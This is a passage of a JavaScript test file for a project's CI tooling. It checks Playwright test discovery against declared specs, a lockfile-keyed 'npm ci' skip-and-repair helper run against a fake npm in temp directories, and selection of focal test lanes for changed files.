  assert.equal(failed.results[0].state, "list-error");
  assert.match(failed.results[0].detail, /config boom/);
  const errored = runContrast(root, ["playwright.domain.config.ts"], () => ({
    status: 0,
    stdout: JSON.stringify({ suites: [], errors: [{ message: "loader boom" }] }),
    stderr: "",
  }));
  assert.equal(errored.results[0].state, "list-error");
  const stray = runContrast(root, ["playwright.domain.config.ts"], () => ({
    status: 0,
    stdout: listJson([
      ["chromium", "task443-boot-menus.spec.ts"],
      ["chromium", "undeclared.spec.ts"],
    ]),
    stderr: "",
  }));
  assert.deepEqual(stray.results[0].unexpected, ["chromium::undeclared.spec.ts"]);
});

// TASK-500 (R11-K): cold-checkout contract. Without the lockfile
// install the real lister must name the missing local binary and
// the remedy, attempt no implicit npx download, and surface as
// list-error (never a false PASS). The Full stage owns the bounded
// preparation (npm-ci-if-stale from the lock, warm = key-match
// skip); Quick stays free of discovery entirely.
test("TASK-500 missing local binary is a named diagnostic, never implicit acquisition or PASS", (t) => {
  const root = makeDiscoveryFixture(t, { declared: ["task443-boot-menus.spec.ts"], specText: TASK443_TAGGED });
  assert.equal(localPlaywrightBin(root), join(root, "frontend", "node_modules", ".bin", "playwright"));
  const listed = realLister(root, "playwright.domain.config.ts");
  assert.equal(listed.status, 1);
  assert.match(listed.stderr, /playwright binary missing:/);
  assert.match(listed.stderr, /npm-ci-if-stale\.sh/);
  assert.match(listed.stderr, /No implicit download attempted\./);
  const { results, ok } = runContrast(root, ["playwright.domain.config.ts"]);
  assert.equal(ok, false, "cold tree cannot PASS discovery");
  assert.equal(results[0].state, "list-error");
  assert.match(results[0].detail, /playwright binary missing:/);
});

test("TASK-500 Full prepares from the lock before discovery; Quick carries no discovery", () => {
  const full = readFileSync(join(REPO, "pipelines/ci/full.pipeline.kts"), "utf8");
  const stageStart = full.indexOf('stage("playwright-discovery")');
  assert.ok(stageStart >= 0, "playwright-discovery stage exists");
  const stage = full.slice(stageStart, full.indexOf('stage("', stageStart + 1));
  const prep = stage.indexOf("npm-ci-if-stale.sh");
  const lister = stage.indexOf("node tools/pipeline-inventory/playwright-discovery.mjs");
  assert.ok(prep >= 0, "bounded lock install is wired in the discovery stage");
  assert.ok(lister > prep, "lock install runs before the lister (cold), and its key-match skip is the warm path");
  const quick = readFileSync(join(REPO, "pipelines/ci/quick.pipeline.kts"), "utf8");
  assert.ok(!quick.includes("playwright-discovery"), "Quick intact: no Playwright discovery stage added there");
});

// TASK-726 (R26 b47): the default discovery set is every config a
// pipeline executes — smoke/persistence/a11y/performance cohorts and
// the dedicated titular focals included — derived from the pipeline
// steps themselves, never a second hardcoded list. The pin below is
// the current gate-executed set (14 full.pipeline.kts invocations +
// performance); adding a titular step updates it deliberately.
test("TASK-726 gateExecutedConfigs is the pipeline-executed set (cohorts + dedicated titulars)", () => {
  assert.deepEqual(gateExecutedConfigs(REPO), [
    "playwright.a11y.config.ts",
    "playwright.domain.config.ts",
    "playwright.full.config.ts",
    "playwright.performance.config.ts",
    "playwright.persistence.config.ts",
    "playwright.smoke.config.ts",
    "playwright.task522.config.ts",
    "playwright.task523.config.ts",
    "playwright.task529.config.ts",
    "playwright.task565.config.ts",
    "playwright.task567.config.ts",
    "playwright.task581.config.ts",
    "playwright.task586.config.ts",
    "playwright.task595.config.ts",
    "playwright.task619.config.ts",
    "playwright.task809.config.ts",
    "playwright.task820.config.ts",
    "playwright.task821.config.ts",
  ]);
  // The unreferenced dev-default config is not gate-executed.
  assert.ok(!gateExecutedConfigs(REPO).includes("playwright.config.ts"));
});

// TASK-726: semantic case identity for before/after comparison —
// same cases through the same projects compares identical; an
// absent or added case (and a duplicated-title count change) is
// named. Discovery identity only: nothing here claims execution.
test("TASK-726 semantic cases compare by identity (absent/added/duplicate detected)", () => {
  const listing = (specs) =>
    JSON.stringify({
      suites: [
        {
          title: "a.spec.ts",
          file: "a.spec.ts",
          specs,
          suites: [],
        },
      ],
      errors: [],
    });
  const before = parseListJson(
    listing([
      { title: "one", file: "a.spec.ts", tests: [{ projectName: "chromium", title: "one" }, { projectName: "chromium", title: "one" }] },
      { title: "two", file: "a.spec.ts", tests: [{ projectName: "tasks", title: "two" }] },
    ]),
  ).cases;
  assert.deepEqual(compareCases(before, [...before]), { identical: true, added: [], removed: [] });
  const shrunk = parseListJson(
    listing([{ title: "one", file: "a.spec.ts", tests: [{ projectName: "chromium", title: "one" }] }]),
  ).cases;
  const diff = compareCases(before, shrunk);
  assert.equal(diff.identical, false);
  assert.deepEqual(diff.added, []);
  assert.equal(diff.removed.length, 2, "the lost duplicate listing and the lost tasks case are both named");
  assert.ok(diff.removed[0].startsWith("chromium::a.spec.ts::"), diff.removed[0]);
  const grown = compareCases(shrunk, before);
  assert.equal(grown.added.length, 2);
  assert.deepEqual(grown.removed, []);
});

// TASK-726: grep-only projects (persistence shape: grep set, no
// testMatch) declare the @tag-tagged specs; a tagged spec
// discovering nothing is zero-tests, and an empty declaration is
// vacuous mismatch — never a PASS over empty sets.
test("TASK-726 grep-only declaration filters by tag; empty declaration is vacuous", (t) => {
  const root = mkdtempSync(join(tmpdir(), "discovery-grep-only-"));
  t.after(() => rmSync(root, { recursive: true, force: true }));
  const write = (rel, content) => {
    const path = join(root, rel);
    mkdirSync(join(path, ".."), { recursive: true });
    writeFileSync(path, content);
  };
  write(
    "frontend/playwright.persistence.config.ts",
    'export default { grep: /@persistence/, projects: [{ name: "chromium" }] };\n',
  );
  write("frontend/tests/tagged.spec.ts", 'test.describe("p", { tag: ["@persistence"] }, () => {});\n');
  write("frontend/tests/untagged.spec.ts", 'test.describe("u", () => {});\n');
  write("pipelines/ci/full.pipeline.kts", 'sh("npx playwright test --config=playwright.persistence.config.ts")\n');
  write("pipelines/ci/quick.pipeline.kts", 'sh("true")\n');
  write("pipelines/gates/contracts.pipeline.kts", 'sh("true")\n');
  write("pipelines/maintenance/performance.pipeline.kts", 'sh("true")\n');
  const okRun = runContrast(root, ["playwright.persistence.config.ts"], () => ({
    status: 0,
    stdout: listJson([["chromium", "tagged.spec.ts"]]),
    stderr: "",
  }));
  assert.equal(okRun.results[0].state, "discovered", "untagged spec is not declared by the grep-only project");
  assert.equal(okRun.results[0].declaredPairs, 1);
  const emptyRun = runContrast(root, ["playwright.persistence.config.ts"], () => ({ status: 0, stdout: listJson([]), stderr: "" }));
  assert.equal(emptyRun.ok, false);
  assert.deepEqual(emptyRun.results[0].zeroTests, ["chromium::tagged.spec.ts"]);

  const vacuousRoot = makeDiscoveryFixture(t, { declared: [], specText: TASK443_TAGGED });
  const vacuousRun = runContrast(vacuousRoot, ["playwright.domain.config.ts"], () => ({ status: 0, stdout: listJson([]), stderr: "" }));
  assert.equal(vacuousRun.results[0].vacuous, true, "zero declared pairs is vacuous, never PASS");
  assert.equal(vacuousRun.results[0].state, "mismatch");
});

// TASK-726: every on-disk Playwright config is a thin declaration
// over the shared factory — scenario identity (project names,
// testMatch/grep literals, ports) stays in the config file for the
// static inventory, boilerplate lives in playwright.factory.ts.
test("TASK-726 every playwright config delegates to the declarative factory", () => {
  assert.ok(existsSync(join(REPO, "frontend/playwright.factory.ts")), "factory exists");
  // Tracked configs only: an untracked work-in-progress config in a
  // shared tree (playwright.task697.config.ts at TASK-726 time) is
  // its owner's to convert when it lands, not this pin's to fail on.
  const tracked = new Set(
    spawnSync("git", ["ls-files", "frontend/playwright*.config.ts"], { cwd: REPO, encoding: "utf8" })
      .stdout.trim()
      .split("\n")
      .map((f) => f.replace("frontend/", "")),
  );
  for (const config of specCoverage(REPO).diskConfigs.filter((c) => tracked.has(c))) {
    const text = readFileSync(join(REPO, "frontend", config), "utf8");
    assert.match(text, /from "\.\/playwright\.factory\.ts"/, `${config} imports the factory`);
    assert.match(text, /definePlaywrightConfig\(\{/, `${config} declares via the factory`);
    assert.ok(!/defineConfig\(/.test(text), `${config} carries no direct defineConfig boilerplate`);
  }
});

// TASK-516 (R12-M): a warm key must not bless a half-installed tree.
// The helper gates the skip on a completeness postcondition (hidden
// lock + required packages + their .bin links). Fixtures run the real
// tools/npm-ci-if-stale.sh in a temp dir against a fake `npm` first
// on PATH: no network, and the fake logs every invocation so tests
// can count `npm ci` runs exactly (0 healthy/missing-link, 1 repair).
function makeNpmCiFixture(t, { mode = "ok", cold = false } = {}) {
  const dir = mkdtempSync(join(tmpdir(), "npm-ci-if-stale-test-"));
  t.after(() => rmSync(dir, { recursive: true, force: true }));
  const write = (rel, content, executable = false) => {
    const path = join(dir, rel);
    mkdirSync(join(path, ".."), { recursive: true });
    writeFileSync(path, content);
    if (executable) chmodSync(path, 0o755);
  };
  const pkgJson = '{"name":"fixture","devDependencies":{"@playwright/test":"^1.0.0","vite":"^6.0.0"}}\n';
  const lockJson = '{"name":"fixture","lockfileVersion":3,"packages":{"node_modules/@playwright/test":{},"node_modules/vite":{}}}\n';
  write("package.json", pkgJson);
  write("package-lock.json", lockJson);
  const sha = (s) => createHash("sha256").update(s).digest("hex");
  const key = sha(`${sha(lockJson)}  package-lock.json\n${sha(pkgJson)}  package.json\n`);
  const writeCompleteTree = () => {
    write("node_modules/.package-lock.json", lockJson);
    write("node_modules/@playwright/test/package.json", "{}\n");
    write("node_modules/@playwright/test/cli.js", "#!/usr/bin/env node\n", true);
    write("node_modules/vite/package.json", "{}\n");
    write("node_modules/vite/bin/vite.js", "#!/usr/bin/env node\n", true);
    mkdirSync(join(dir, "node_modules/.bin"), { recursive: true });
    symlinkSync("../@playwright/test/cli.js", join(dir, "node_modules/.bin/playwright"));
    symlinkSync("../vite/bin/vite.js", join(dir, "node_modules/.bin/vite"));
    write("node_modules/.pipeline-key", `${key}\n`);
  };
  if (!cold) writeCompleteTree();
  const log = join(dir, "fake-npm.log");
  writeFileSync(log, "");
  const fakeBin = join(dir, "fakebin");
  mkdirSync(fakeBin, { recursive: true });
  const fakeNpm = join(fakeBin, "npm");
  writeFileSync(
    fakeNpm,
    `#!/usr/bin/env bash
printf '%s\\n' "$*" >> "$FAKE_NPM_LOG"
case "$FAKE_NPM_MODE" in
  fail) echo "fake npm ci failed" >&2; exit 3 ;;
  broken) exit 0 ;;
esac
rm -rf node_modules
mkdir -p node_modules/.bin node_modules/@playwright/test node_modules/vite/bin
printf '{"name":"fixture","packages":{"node_modules/@playwright/test":{},"node_modules/vite":{}}}\\n' > node_modules/.package-lock.json
printf '{}\\n' > node_modules/@playwright/test/package.json
printf '#!/usr/bin/env node\\n' > node_modules/@playwright/test/cli.js
printf '{}\\n' > node_modules/vite/package.json
printf '#!/usr/bin/env node\\n' > node_modules/vite/bin/vite.js
chmod +x node_modules/@playwright/test/cli.js node_modules/vite/bin/vite.js
ln -s ../@playwright/test/cli.js node_modules/.bin/playwright
ln -s ../vite/bin/vite.js node_modules/.bin/vite
`,
  );
  chmodSync(fakeNpm, 0o755);
  const run = () => {
    const res = spawnSync("bash", [join(REPO, "tools/npm-ci-if-stale.sh")], {
      cwd: dir,
      encoding: "utf8",
      env: {
        ...process.env,
        PATH: `${fakeBin}:${process.env.PATH}`,
        FAKE_NPM_LOG: log,
        FAKE_NPM_MODE: mode,
      },
    });
    const npmCalls = readFileSync(log, "utf8").split("\n").filter((l) => l.trim() !== "");
    return { status: res.status, stdout: res.stdout ?? "", stderr: res.stderr ?? "", npmCalls };
  };
  const assertComplete = () => {
    for (const rel of [
      "node_modules/.package-lock.json",
      "node_modules/@playwright/test/package.json",
      "node_modules/@playwright/test/cli.js",
      "node_modules/vite/package.json",
      "node_modules/vite/bin/vite.js",
      "node_modules/.bin/playwright",
      "node_modules/.bin/vite",
    ]) assert.ok(existsSync(join(dir, rel)), `${rel} present`);
    assert.equal(readFileSync(join(dir, "node_modules/.pipeline-key"), "utf8").trim(), key, "key matches manifests");
  };
  return { dir, key, run, assertComplete };
}

test("TASK-516 healthy warm tree skips npm ci entirely", (t) => {
  const f = makeNpmCiFixture(t);
  const r = f.run();
  assert.equal(r.status, 0, r.stderr);
  assert.match(r.stdout, /key match, skipping npm ci/);
  assert.deepEqual(r.npmCalls, [], "no npm invocation on a healthy warm tree");
  f.assertComplete();
});

test("TASK-516 warm tree missing only the playwright .bin link is repaired without npm ci", (t) => {
  const f = makeNpmCiFixture(t);
  unlinkSync(join(f.dir, "node_modules/.bin/playwright"));
  const r = f.run();
  assert.equal(r.status, 0, r.stderr);
  assert.match(r.stdout, /TASK-516/);
  assert.match(r.stdout, /node_modules\/\.bin\/playwright/);
  assert.match(r.stdout, /without npm ci/);
  assert.deepEqual(r.npmCalls, [], "link recreation needs no npm ci");
  f.assertComplete();
});

test("TASK-516 warm key with truncated @playwright/test package is repaired by one npm ci from the lock", (t) => {
  const f = makeNpmCiFixture(t);
  unlinkSync(join(f.dir, "node_modules/@playwright/test/cli.js"));
  writeFileSync(join(f.dir, "node_modules/@playwright/test/package.json"), "");
  const r = f.run();
  assert.equal(r.status, 0, r.stderr);
  assert.match(r.stdout, /TASK-516/);
  assert.match(r.stdout, /@playwright\/test\/cli\.js/);
  assert.deepEqual(r.npmCalls, ["ci"], "exactly one npm ci");
  f.assertComplete();
});

test("TASK-516 warm key with missing .bin directory or hidden lock runs one npm ci", (t) => {
  const noBin = makeNpmCiFixture(t);
  rmSync(join(noBin.dir, "node_modules/.bin"), { recursive: true, force: true });
  const r1 = noBin.run();
  assert.equal(r1.status, 0, r1.stderr);
  assert.match(r1.stdout, /TASK-516/);
  assert.deepEqual(r1.npmCalls, ["ci"]);
  noBin.assertComplete();

  const noLock = makeNpmCiFixture(t);
  unlinkSync(join(noLock.dir, "node_modules/.package-lock.json"));
  const r2 = noLock.run();
  assert.equal(r2.status, 0, r2.stderr);
  assert.match(r2.stdout, /\.package-lock\.json/);
  assert.deepEqual(r2.npmCalls, ["ci"]);
  noLock.assertComplete();
});

test("TASK-516 cold and stale trees still install once from the lock (TASK-396 behavior preserved)", (t) => {
  const cold = makeNpmCiFixture(t, { cold: true });
  const r1 = cold.run();
  assert.equal(r1.status, 0, r1.stderr);
  assert.deepEqual(r1.npmCalls, ["ci"]);
  cold.assertComplete();

  const stale = makeNpmCiFixture(t);
  writeFileSync(join(stale.dir, "node_modules/.pipeline-key"), `${"0".repeat(64)}\n`);
  const r2 = stale.run();
  assert.equal(r2.status, 0, r2.stderr);
  assert.deepEqual(r2.npmCalls, ["ci"]);
  stale.assertComplete();
});

test("TASK-516 repair that stays incomplete fails explicitly, runs npm ci once, and writes no valid key", (t) => {
  const f = makeNpmCiFixture(t, { mode: "broken" });
  unlinkSync(join(f.dir, "node_modules/@playwright/test/cli.js"));
  const r = f.run();
  assert.notEqual(r.status, 0, "persistent incompleteness must fail");
  assert.match(r.stderr, /still incomplete.*TASK-516/s);
  assert.match(r.stderr, /@playwright\/test\/cli\.js/);
  assert.deepEqual(r.npmCalls, ["ci"], "one bounded repair attempt, no retry loop");
  assert.equal(existsSync(join(f.dir, "node_modules/.pipeline-key")), false, "no valid evidence for a broken tree");
});

test("TASK-516 failed npm ci propagates nonzero and leaves no valid key", (t) => {
  const f = makeNpmCiFixture(t, { mode: "fail" });
  unlinkSync(join(f.dir, "node_modules/@playwright/test/cli.js"));
  const r = f.run();
  assert.notEqual(r.status, 0, "npm ci failure must fail the helper");
  assert.match(r.stderr, /fake npm ci failed/);
  assert.deepEqual(r.npmCalls, ["ci"]);
  assert.equal(existsSync(join(f.dir, "node_modules/.pipeline-key")), false, "no valid evidence after a failed install");
});

test("TASK-478 real configs derive the cohort union from per-project declarations", () => {
  const domain = configProjects(REPO, "playwright.domain.config.ts");
  const chromium = domain.projects.find((p) => p.name === "chromium");
  assert.equal(chromium.grep, "domain");
  assert.ok(chromium.testMatch.includes("task443-boot-menus.spec.ts"), "TASK-443 declared in its project (single declaration)");
  for (const f of [
    "task469-save-failure-keeps-draft.spec.ts",
    "task470-open-file-guard.spec.ts",
    "task476-hierarchy-search-cutoff.spec.ts",
    "task476-hierarchy-virtualized-search.spec.ts",
    // TASK-489: R9+R10 wave @domain focals absorbed into domain chromium.
    "task471-code-list-polling.spec.ts",
    "task484-undo-redo-real.spec.ts",
    // TASK-503: R11 wave @domain focal absorbed into domain chromium.
    "task492-last-edit-intent.spec.ts",
    // TASK-519: R12 wave @domain focals absorbed into domain chromium.
    "task510-code-leave-gate.spec.ts",
    "task518-stay-on-active-click.spec.ts",
    // TASK-554: UX wave @domain focals absorbed into domain chromium.
    "task547-code-context-bar.spec.ts",
    "task548-code-visible-save.spec.ts",
    "task549-code-back.spec.ts",
    "task550-toast-feedback.spec.ts",
  ]) {
    assert.ok(chromium.testMatch.includes(f), `${f} wired into domain chromium`);
  }
  assert.equal(domain.union.length, 66, "53 pre-existing + 4 TASK-478 wave specs + 2 TASK-489 wave specs + 1 TASK-503 wave spec + 2 TASK-519 wave specs + 4 TASK-554 wave specs");
  const full = configProjects(REPO, "playwright.full.config.ts");
  const tasks = full.projects.find((p) => p.name === "tasks");
  assert.ok(tasks.testMatch.includes("task472-rejected-entity-selection.spec.ts"), "task472 wired into full tasks");
  assert.ok(tasks.testMatch.includes("task474-multiselect.spec.ts"), "task474 wired into full tasks");
  // TASK-489: R9+R10 wave untagged focals absorbed into full tasks.
  for (const f of [
    "task483-logic-read-health.spec.ts",
    "task485-logic-binding-domain.spec.ts",
    "task486-duplicate-cardinality.spec.ts",
    "task488-provisional-scene-identity.spec.ts",
    // TASK-503: R11 wave untagged focals absorbed into full tasks.
    "task493-first-save-identity.spec.ts",
    "task496-selection-intent.spec.ts",
    // TASK-519: R12 wave untagged focals absorbed into full tasks.
    "task504-save-receipt.spec.ts",
    "task505-custody-real.spec.ts",
    "task512-selection-history.spec.ts",
    // TASK-554: UX wave untagged focals absorbed into full tasks.
    "task537-multi-scene.spec.ts",
    "task538-open-sample-guard.spec.ts",
    "task539-new-scene-empty.spec.ts",
    "task541-undo-history-state.spec.ts",
    "task542-load-no-saved-project.spec.ts",
    "task543-example-cta.spec.ts",
    "task545-hierarchy-search-empty.spec.ts",
    "task546-compact-mode-surface.spec.ts",
    "task551-mode-focus-escape.spec.ts",
    "task552-playground-language.spec.ts",
    "task553-chrome-consolidation.spec.ts",
    // TASK-574: R15 LUMI wave untagged focals absorbed into full tasks
    // (task565/task567 run as titular dedicated steps instead: their
    // own hardcode vite origins).
    "task556-lumi-import.spec.ts",
    "task557-lumi-gui.spec.ts",
    "task559-lumi-cross.spec.ts",
    "task561-lumi-hybrid-e014.spec.ts",
    "task562-discovery-measure.spec.ts",
    "task568-lumi-camera-hud.spec.ts",
    "task570-discovery.spec.ts",
    "task571-play-match-surface.spec.ts",
    "task573-create-activates.spec.ts",
  ]) {
    assert.ok(tasks.testMatch.includes(f), `${f} wired into full tasks`);
  }
  assert.ok(full.projects.find((p) => p.name === "chromium").testMatch.includes("task540-inspector-validation.spec.ts"), "task540 wired into full chromium");
  const w800 = full.projects.find((p) => p.name === "w800");
  assert.ok(w800.testMatch.includes("task768-map-studio.spec.ts"), "task768 wired into full w800");
  assert.ok(w800.testMatch.includes("task769-auto-layer-preview.spec.ts"), "task769 wired into full w800");
  const serial = full.projects.find((p) => p.name === "serial");
  assert.ok(serial.testMatch.includes("task758-studio-window.spec.ts"), "task758 wired into full serial");
  assert.ok(serial.testMatch.includes("task764-atlas-window.spec.ts"), "task764 wired into full serial");
  assert.ok(serial.testMatch.includes("task763-sprite-studio-window.spec.ts"), "task763 wired into full serial");
  assert.ok(serial.testMatch.includes("task810-entity-create-parity.spec.ts"), "task810 wired into full serial");
  assert.ok(serial.testMatch.includes("task765-sprite-to-atlas.spec.ts"), "task765 wired into full serial");
  assert.ok(serial.testMatch.includes("task766-atlas-set-delivery.spec.ts"), "task766 wired into full serial");
  assert.ok(w800.testMatch.includes("task757-world-open-level.spec.ts"), "task757 wired into full w800");
  assert.ok(serial.testMatch.includes("task782-resource-definition.spec.ts"), "task782 wired into full serial");
  assert.ok(serial.testMatch.includes("task776-sound-studio-window.spec.ts"), "task776 wired into full serial");
  assert.ok(serial.testMatch.includes("task760-rig-scope.spec.ts"), "task760 wired into full serial");
  assert.ok(serial.testMatch.includes("task759-studio-layout.spec.ts"), "task759 wired into full serial");
  assert.ok(serial.testMatch.includes("task761-rig-animation-tracks.spec.ts"), "task761 wired into full serial");
  assert.ok(serial.testMatch.includes("task762-rig-rotation-key.spec.ts"), "task762 wired into full serial");
  assert.ok(serial.testMatch.includes("task767-sprite-clips.spec.ts"), "task767 wired into full serial");
  assert.ok(w800.testMatch.includes("task770-world-fullscreen.spec.ts"), "task770 wired into full w800");
  assert.ok(w800.testMatch.includes("task771-world-region-regen.spec.ts"), "task771 wired into full w800");
  assert.ok(serial.testMatch.includes("task772-physics-studio.spec.ts"), "task772 wired into full serial");
  assert.ok(serial.testMatch.includes("task780-logic-graph-fullscreen.spec.ts"), "task780 wired into full serial");
  assert.ok(serial.testMatch.includes("task783-scene-return.spec.ts"), "task783 wired into full serial");
  assert.ok(serial.testMatch.includes("task788-play-tick-inspection.spec.ts"), "task788 wired into full serial");
  assert.ok(serial.testMatch.includes("task791-build-track.spec.ts"), "task791 wired into full serial");
  assert.ok(serial.testMatch.includes("task792-gravedad-edit.spec.ts"), "task792 wired into full serial");
  assert.ok(full.projects.find((p) => p.name === "wide").testMatch.includes("task775-sprite-material-compare.spec.ts"), "task775 wired into full wide");
  assert.ok(full.projects.find((p) => p.name === "tasks").testMatch.includes("task786-agent-proposal-review.spec.ts"), "task786 wired into full tasks");
  assert.ok(serial.testMatch.includes("task793-capability-consultation.spec.ts"), "task793 wired into full serial");
  assert.ok(serial.testMatch.includes("task785-character-recipe.spec.ts"), "task785 wired into full serial");
  assert.ok(serial.testMatch.includes("task790-studio-cost.spec.ts"), "task790 wired into full serial");
  assert.ok(serial.testMatch.includes("task774-illumination-studio.spec.ts"), "task774 wired into full serial");
  assert.ok(serial.testMatch.includes("task777-localization-hud.spec.ts"), "task777 wired into full serial");
  assert.ok(serial.testMatch.includes("task778-screen-flow-window.spec.ts"), "task778 wired into full serial");
  assert.ok(serial.testMatch.includes("task781-code-editor-return.spec.ts"), "task781 wired into full serial");
  assert.ok(serial.testMatch.includes("task787-diagnostic-navigation.spec.ts"), "task787 wired into full serial");
  assert.ok(serial.testMatch.includes("task808-provenance.spec.ts"), "task808 wired into full serial");
  assert.equal(full.union.length, 227, "160 pre-existing + 2 TASK-478 wave specs + 4 TASK-489 wave specs + 2 TASK-503 wave specs + 3 TASK-519 wave specs + 12 TASK-554 wave specs + 9 TASK-574 wave specs + 1 TASK-758 wave spec + 1 TASK-768 wave spec + 1 TASK-764 wave spec + 1 TASK-763 wave spec + 1 TASK-810 wave spec + 1 TASK-757 wave spec + 1 TASK-765 wave spec + 1 TASK-782 wave spec + 1 TASK-776 wave spec + 1 TASK-760 wave spec + 1 TASK-759 wave spec + 1 TASK-761 wave spec + 1 TASK-762 wave spec + 1 TASK-767 wave spec + 1 TASK-770 wave spec + 1 TASK-772 wave spec + 1 TASK-780 wave spec + 1 TASK-783 wave spec + 1 TASK-786 wave spec + 1 TASK-788 wave spec + 1 TASK-791 wave spec + 1 TASK-792 wave spec + 1 TASK-793 wave spec + 1 TASK-771 wave spec + 1 TASK-785 wave spec + 1 TASK-790 wave spec + 1 TASK-766 wave spec + 1 TASK-769 wave spec + 1 TASK-774 wave spec + 1 TASK-775 wave spec + 1 TASK-777 wave spec + 1 TASK-778 wave spec + 1 TASK-781 wave spec + 1 TASK-787 wave spec + 1 TASK-808 wave spec");
  // The six intentional cross-project duplicate executions survive:
  const counts = {};
  for (const p of projectDeclarations(REPO, "playwright.full.config.ts")) {
    for (const f of p.files) counts[f] = (counts[f] ?? 0) + 1;
  }
  assert.deepEqual(
    Object.entries(counts).filter(([, n]) => n > 1).map(([f]) => f).sort(),
    [
      "load-sample-real-loader.spec.ts",
      "onboarding-no-duplicate.spec.ts",
      "task38-opfs-interruption.spec.ts",
      "tutorial-walkthrough.spec.ts",
      "ux-onboarding.spec.ts",
      "ux-welcome.spec.ts",
    ],
  );
});

test("TASK-478 real --list contrast matches the declaration for domain and full", (t) => {
  if (!existsSync(join(REPO, "frontend/node_modules/.bin/playwright"))) {
    t.skip("playwright not installed (frontend/node_modules missing)");
    return;
  }
  const { results } = runContrast(REPO);
  for (const r of results) {
    assert.notEqual(r.state, "list-error", `${r.config}: ${r.detail}`);
    assert.deepEqual(r.zeroTests, [], `${r.config} zero-tests`);
    assert.deepEqual(r.unexpected, [], `${r.config} unexpected`);
  }
  // Intent may still name specs owned by in-flight wave tasks whose
  // files are not committed yet; every committed @domain spec must be
  // declared or covered whole elsewhere. On a settled tree
  // intentMissing is empty (task471/task484 wired by TASK-489).
  for (const f of results.flatMap((r) => r.intentMissing).map((s) => s.split(" ")[0])) {
    assert.ok(f.startsWith("task471-") || f.startsWith("task484-"), `unexpected intent-missing: ${f}`);
  }
});

// TASK-487 (R10-G): bridge witnesses + same spec/config/route map.
// Before: engine-bridge.ts/bridge-call.ts selected no browser lane,
// and a 455/459 spec change fell to the generic no-config order
// (Playwright discovers 0 tests there: every default project is
// grep-filtered and both specs are untagged). Now any of spec,
// config or route selects the dedicated lane once, --list-verified.
const WITNESS_LANES_487 = {
  "playwright.task442.config.ts":
    "cd frontend && npx playwright test --config=playwright.task442.config.ts tests/task442-wasm-availability.spec.ts",
  "playwright.task455.config.ts":
    "cd frontend && npx playwright test --config=playwright.task455.config.ts tests/task455-add-component-degraded.spec.ts",
  "playwright.task459.config.ts":
    "cd frontend && npx playwright test --config=playwright.task459.config.ts tests/task459-logic-capability.spec.ts",
};
const WITNESS_PAIRS_487 = {
  "playwright.task442.config.ts": ["task442", "task442-wasm-availability.spec.ts"],
  "playwright.task455.config.ts": ["task455", "task455-add-component-degraded.spec.ts"],
  "playwright.task459.config.ts": ["task459", "task459-logic-capability.spec.ts"],
};
const okLister487 = (config) => ({
  status: 0,
  stdout: listJson([WITNESS_PAIRS_487[config] ?? ["chromium", "other.spec.ts"]]),
  stderr: "",
});
const laneHits487 = (plan, command) => plan.steps.filter((s) => s.command === command).length;

test("TASK-487 spec, config and bridge route select the same verified lane once each", () => {
  const cases = [
    ["frontend/tests/task455-add-component-degraded.spec.ts", "playwright.task455.config.ts"],
    ["frontend/playwright.task455.config.ts", "playwright.task455.config.ts"],
    ["frontend/tests/task459-logic-capability.spec.ts", "playwright.task459.config.ts"],
    ["frontend/playwright.task459.config.ts", "playwright.task459.config.ts"],
    ["frontend/tests/task442-wasm-availability.spec.ts", "playwright.task442.config.ts"],
  ];
  for (const [changed, config] of cases) {
    const plan = planSelection(REPO, [changed], { listChecker: okLister487 });
    assert.equal(plan.mode, "focal", changed);
    assert.equal(laneHits487(plan, WITNESS_LANES_487[config]), 1, `verified lane once for ${changed}`);
    assert.ok(
      !plan.steps.some((s) => /^cd frontend && npx playwright test tests\//.test(s.command)),
      `no generic no-config lane for ${changed}`,
    );
  }
  for (const route of ["frontend/src/engine-bridge.ts", "frontend/src/services/bridge-call.ts"]) {
    const plan = planSelection(REPO, [route], { listChecker: okLister487 });
    assert.equal(plan.mode, "focal", route);
    for (const command of Object.values(WITNESS_LANES_487))
      assert.equal(laneHits487(plan, command), 1, `${command} once for ${route}`);
    assert.ok(!plan.steps.some((s) => s.command.includes("task447")), `bridge change fires no course lane: ${route}`);
    assert.equal(plan.impact.focalWitnesses.length, 3, `three witnesses recorded for ${route}`);
  }
  // Dedup across spec+config+route triggers in one plan.
  const combined = planSelection(
    REPO,
    [
      "frontend/src/engine-bridge.ts",
      "frontend/src/services/bridge-call.ts",
      "frontend/tests/task455-add-component-degraded.spec.ts",
      "frontend/playwright.task459.config.ts",
    ],
    { listChecker: okLister487 },
  );
  for (const command of Object.values(WITNESS_LANES_487))
    assert.equal(laneHits487(combined, command), 1, `combined change keeps ${command} once`);
});

test("TASK-487 unrelated src change selects no bridge or course witness", () => {
  const plan = planSelection(REPO, ["frontend/src/services/webmcp-adapter.ts"], { listChecker: okLister487 });
  assert.equal(plan.mode, "focal");
  for (const command of Object.values(WITNESS_LANES_487)) assert.equal(laneHits487(plan, command), 0);
  assert.ok(!plan.steps.some((s) => s.command.includes("task447")));
});

test("TASK-487 dedicated resolution derives from the TASK-478 declaration, incl. post-table wave specs", (t) => {
  assert.equal(resolveFocalConfig(REPO, "frontend/tests/task455-add-component-degraded.spec.ts")?.config, "playwright.task455.config.ts");
  assert.equal(resolveFocalConfig(REPO, "frontend/tests/task459-logic-capability.spec.ts")?.config, "playwright.task459.config.ts");
  const spec469 = "frontend/tests/task469-save-failure-keeps-draft.spec.ts";
  const config483 = "frontend/playwright.task483.config.ts";
  if (!existsSync(join(REPO, spec469)) || !existsSync(join(REPO, config483))) {
    t.skip("wave specs/configs not on disk yet");
    return;
  }
  // task469/task483 configs are absent from the frozen FOCAL_SPEC_LANES
  // table: only derivation from on-disk declarations can select them.
  // TASK-501 injects discovery (hermetic); real --list is proven by
  // the skip-guarded real test below.
  const waveLister501 = () => ({
    status: 0,
    stdout: listJson([
      ["task469", "task469-save-failure-keeps-draft.spec.ts"],
      ["task483", "task483-logic-read-health.spec.ts"],
    ]),
    stderr: "",
  });
  const plan469 = planSelection(REPO, [spec469], { listChecker: waveLister501 });
  assert.equal(
    laneHits487(plan469, "cd frontend && npx playwright test --config=playwright.task469.config.ts tests/task469-save-failure-keeps-draft.spec.ts"),
    1,
    "spec469 derives its task469 config without a manual entry",
  );
  const plan483 = planSelection(REPO, [config483], { listChecker: waveLister501 });
  assert.equal(
    laneHits487(plan483, "cd frontend && npx playwright test --config=playwright.task483.config.ts tests/task483-logic-read-health.spec.ts"),
    1,
    "config483 derives its declared spec without a manual entry",
  );
});

test("TASK-487 --list failure or zero tests escalates to full without focal leaks", () => {
  const route = "frontend/src/engine-bridge.ts";
